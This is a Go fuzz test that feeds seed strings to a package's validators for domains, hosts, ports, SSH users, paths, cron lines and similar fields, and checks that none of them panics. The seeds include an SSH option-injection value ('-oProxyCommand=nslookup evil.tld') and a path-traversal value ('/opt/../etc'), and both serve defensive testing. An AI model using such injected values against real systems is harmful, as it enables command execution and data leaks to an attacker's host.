package validate

import "testing"

func FuzzValidators(f *testing.F) {
	seeds := []string{
		"", "example.com", "cloud.example.com", "1.2.3.4", "dev.local",
		"2222", "0", "65535", "Etc/UTC", "Europe/Madrid",
		"admin@example.com", "dev@local", "b2:mybucket/domus",
		"prod", "a.b_c-d", "cloud-admin", "/opt/testproject",
		"/opt/../etc", "nginx:1.27", "v1.2.3", "*/15 * * * *",
		"https://auth.example.com", "auth.example.com:9000",
		`{{ env "S3_ACCESS_KEY" }}`, "has space", "quo'te", "new\nline",
		"-oProxyCommand=nslookup evil.tld",
	}
	for _, s := range seeds {
		f.Add(s)
	}

	// One entry per exported string validator in validate.go.
	rules := []struct {
		name string
		fn   func(string) error
	}{
		{"Domain", Domain},
		{"Host", Host},
		{"Port", Port},
		{"Timezone", Timezone},
		{"Email", Email},
		{"EmailShape", EmailShape},
		{"ResticRepo", ResticRepo},
		{"Slug", Slug},
		{"Token", Token},
		{"SSHUser", SSHUser},
		{"Path", Path},
		{"RemoteDir", RemoteDir},
		{"Image", Image},
		{"Tag", Tag},
		{"CronLine", CronLine},
		{"Upstream", Upstream},
		{"Label", Label},
		{"PlainText", PlainText},
		{"EnvRefOrPlainText", EnvRefOrPlainText},
	}

	f.Fuzz(func(t *testing.T, in string) {
		for _, r := range rules {
			// Recover to name the offending rule instead of crashing the
			// whole target on the first suspect.
			func() {
				defer func() {
					if p := recover(); p != nil {
						t.Fatalf("validate.%s panicked on %q: %v", r.name, in, p)
					}
				}()
				_ = r.fn(in)
			}()
		}
	})
}
